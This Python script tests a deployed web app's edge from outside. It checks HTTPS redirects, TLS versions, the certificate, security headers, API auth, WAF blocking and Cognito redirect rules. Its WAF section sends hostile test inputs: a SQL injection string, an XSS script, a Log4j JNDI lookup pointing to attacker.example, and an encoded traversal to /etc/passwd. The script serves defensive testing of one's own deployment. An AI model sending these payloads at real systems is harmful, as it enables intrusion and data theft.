"""Checks the live edge (step 4) from the outside, the way a browser or an
attacker would see it. Standard library only. Prints PASS or FAIL per check.

usage: python scripts/test-edge.py <app-host> <cognito-domain> <client-id>

The host names are never printed, so the output can go in the evidence
folder and the article as it is.
"""

import http.client
import json
import os
import socket
import ssl
import sys
import urllib.parse
import warnings

# The test offers TLS 1.0 and 1.1 on purpose, to see the server refuse them.
warnings.filterwarnings("ignore", category=DeprecationWarning, module=__name__)

APP, COGNITO, CLIENT_ID = sys.argv[1], sys.argv[2], sys.argv[3]
results = []

# Optional: EDGE_TEST_IP pins the app name to an address, for when a local
# resolver still caches the name as missing. TLS still checks the name.
_pinned_ip = os.environ.get("EDGE_TEST_IP")
if _pinned_ip:
    _getaddrinfo = socket.getaddrinfo

    def _pinned(host, *args, **kwargs):
        return _getaddrinfo(_pinned_ip if host == APP else host, *args, **kwargs)

    socket.getaddrinfo = _pinned


def check(name, ok, detail=""):
    results.append(ok)
    line = f"{'PASS' if ok else 'FAIL'}  {name}"
    print(f"{line:<62} {detail}".rstrip())


def https(path, host=APP, headers=None, method="GET"):
    """One request over TLS to the app's address, with any Host header."""
    ctx = ssl.create_default_context()
    conn = http.client.HTTPSConnection(APP, 443, context=ctx, timeout=10)
    conn.putrequest(method, path, skip_host=True, skip_accept_encoding=True)
    conn.putheader("Host", host)
    for k, v in (headers or {"User-Agent": "taskapp-edge-test/1.0"}).items():
        conn.putheader(k, v)
    conn.endheaders()
    resp = conn.getresponse()
    body = resp.read(2048)
    conn.close()
    return resp.status, {k.lower(): v for k, v in resp.getheaders()}, body


def handshake(version):
    """Returns (negotiated version, cipher) or the error the server sent."""
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.load_default_certs()
    # Let the client offer old versions, so a refusal comes from the server.
    ctx.set_ciphers("DEFAULT:@SECLEVEL=0")
    ctx.minimum_version = version
    ctx.maximum_version = version
    try:
        with socket.create_connection((APP, 443), timeout=10) as raw:
            with ctx.wrap_socket(raw, server_hostname=APP) as tls:
                return tls.version(), tls.cipher()[0], tls.getpeercert()
    except ssl.SSLError as e:
        return None, e.reason or str(e), None


# ---------- HTTP to HTTPS ----------
conn = http.client.HTTPConnection(APP, 80, timeout=10)
conn.request("GET", "/some/path?x=1", headers={"User-Agent": "taskapp-edge-test/1.0"})
r = conn.getresponse()
loc = r.getheader("Location", "")
check("http:// answers 301", r.status == 301, f"got {r.status}")
check("redirect goes to https:// on the same host and path",
      loc == f"https://{APP}:443/some/path?x=1", "scheme " + loc.split(":", 1)[0])
conn.close()

# ---------- TLS ----------
v, c, cert = handshake(ssl.TLSVersion.TLSv1_3)
check("TLS 1.3 accepted", v == "TLSv1.3", f"{v} {c}")
v, c, _ = handshake(ssl.TLSVersion.TLSv1_2)
check("TLS 1.2 accepted with forward secrecy (ECDHE)", v == "TLSv1.2" and "ECDHE" in c, f"{v} {c}")
for old in (ssl.TLSVersion.TLSv1_1, ssl.TLSVersion.TLSv1):
    v, err, _ = handshake(old)
    check(f"{old.name.replace('v', ' ').replace('_', '.')} refused by the server", v is None, err)

if cert:
    sans = [n for t, n in cert.get("subjectAltName", ()) if t == "DNS"]
    issuer = dict(x[0] for x in cert["issuer"]).get("organizationName", "")
    check("certificate is for the app name only", sans == [APP], f"{len(sans)} name(s)")
    check("certificate issued by Amazon", issuer == "Amazon", issuer)

# ---------- Responses and headers ----------
status, h, body = https("/")
check("app name serves the web app", status == 200 and b"<title>" in body, f"got {status}")
check("CSP allows the Cognito domain", COGNITO in h.get("content-security-policy", ""))
check("HSTS header, 1 year", h.get("strict-transport-security", "").startswith("max-age=31536000"),
      h.get("strict-transport-security", "missing"))
check("X-Content-Type-Options: nosniff", h.get("x-content-type-options") == "nosniff")
check("X-Frame-Options: DENY", h.get("x-frame-options") == "DENY")
check("Server header has no version", h.get("server", "nginx") == "nginx", h.get("server", "none"))

status, h404, _ = https("/", host="not-this-app.example")
check("other Host header gets 404", status == 404, f"got {status}")
check("load balancer's own responses have no Server header", "server" not in h404, h404.get("server", ""))

# ---------- The app behind it ----------
status, _, body = https("/config.json")
check("config.json exposes only the Cognito domain and client ID", status == 200 and sorted(json.loads(body)) == ["clientId", "cognitoDomain"])
status, h, body = https("/api/tasks")
check("API refuses a request with no token", status == 401 and h.get("www-authenticate") == "Bearer", f"got {status}")
status, h, _ = https("/api/tasks", headers={"User-Agent": "taskapp-edge-test/1.0", "Authorization": "Bearer not.a.jwt"})
check("API refuses a malformed token", status == 401, f"got {status}")
check("API responses are never cached", h.get("cache-control") == "no-store")

# ---------- WAF ----------
attacks = {
    "SQL injection in the query string is blocked": ("/api/tasks?id=" + urllib.parse.quote("1' OR '1'='1"), None),
    "XSS in the query string is blocked": ("/?q=" + urllib.parse.quote("<script>alert(1)</script>"), None),
    "Log4j lookup in User-Agent is blocked": ("/", {"User-Agent": "${jndi:ldap://attacker.example/a}"}),
    "request with no User-Agent is blocked": ("/", {"Accept": "*/*"}),
}
for name, (path, headers) in attacks.items():
    status, _, _ = https(path, headers=headers)
    check(name, status == 403, f"got {status}")

# Encoded traversal is refused before it reaches anything: the load balancer
# answers 400 for it, or WAF 403 if it gets that far.
status, _, _ = https("/static/..%2f..%2f..%2fetc%2fpasswd")
check("path traversal is refused at the edge", status in (400, 403), f"got {status}")

# ---------- Cognito hosted sign-in ----------
redirect = f"https://{APP}/"
q = {"client_id": CLIENT_ID, "response_type": "code", "scope": "openid email",
     "redirect_uri": redirect, "code_challenge": "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM",
     "code_challenge_method": "S256", "state": "edge-test"}


def cognito(params):
    conn = http.client.HTTPSConnection(COGNITO, 443, context=ssl.create_default_context(), timeout=10)
    conn.request("GET", "/oauth2/authorize?" + urllib.parse.urlencode(params),
                 headers={"User-Agent": "taskapp-edge-test/1.0"})
    r = conn.getresponse()
    out = r.status, r.getheader("Location", "")
    conn.close()
    return out


status, loc = cognito(q)
check("sign-in page opens for the app's redirect URI", status == 302 and "/login" in loc, f"got {status}")
status, loc = cognito({**q, "redirect_uri": "https://attacker.example/"})
check("sign-in refuses any other redirect URI", "redirect_mismatch" in loc or status == 400, f"got {status}")
status, loc = cognito({**q, "response_type": "token"})
check("implicit flow (tokens in the URL) is refused", "unauthorized_client" in loc or status == 400, f"got {status}")

print(f"\n{sum(results)} passed, {len(results) - sum(results)} failed")
sys.exit(0 if all(results) else 1)
